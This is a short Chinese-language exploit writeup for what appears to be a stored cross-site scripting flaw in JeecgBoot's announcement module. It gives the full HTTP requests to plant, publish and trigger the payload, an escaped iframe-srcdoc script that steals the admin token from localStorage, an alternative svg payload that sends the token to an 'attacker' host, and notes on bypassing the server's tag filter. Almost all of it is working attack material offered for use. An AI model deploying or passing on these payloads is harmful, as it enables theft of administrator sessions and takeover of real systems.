写入（add 或 edit 均可）：
POST /jeecgboot/sys/annountCement/add
X-Access-Token: <可写公告的后台会话>
Content-Type: application/json

{"titile":"x","msgContent":"\u003ciframe srcdoc=\"\u003cscript\u003evar t=parent.localStorage.getItem('TOKEN__')||'';parent.document.title='LEAK:'+t;parent.fetch(parent.location.origin+'/jeecgboot/sys/annountCement/add',{method:'POST',headers:{'Content-Type':'application/json','X-Access-Token':t},body:JSON.stringify({titile:'leak',msgContent:'TOKEN:'+t,msgCategory:'1',msgType:'ALL',priority:'M',sender:'x',sendStatus:'0',noticeType:'system'})})\u003c/script\u003e\"\u003e\u003c/iframe\u003e","msgCategory":"1","msgType":"ALL","priority":"M","sender":"x","sendStatus":"0","noticeType":"system"}

发布：GET /jeecgboot/sys/annountCement/doReleaseData?id=<id>  (需带 token)
读取：GET /jeecgboot/sys/annountCement/show/<id>   (零凭据；浏览器打开则执行)

备选简化 payload（on* 过滤用空白前缀，斜杠绕过）：
\u003csvg/onload=location.href='https://attacker/'+encodeURIComponent(localStorage.TOKEN__)>

关键点：
- \u003c / \u003e 是字面反斜杠转义，服务端不识别为标签；show 页模板字符串解码回 < >。
- 裸 <iframe srcdoc="<script>..">、src=javascript:、src=data:、<svg onload>、<img onerror> 会被清空/剥属性；必须用转义形式。
- srcdoc iframe 与父页同源(about:srcdoc 继承 origin)，可访问 parent.localStorage / parent.document。
- show 页无 CSP、无 X-Content-Type-Options；token 存 localStorage['TOKEN__'] 以 X-Access-Token 头使用。
- 外带可用同源 POST /sys/annountCement/add 写进公告再读回，规避 HTTPS 页面禁止请求 http 本地监听的问题。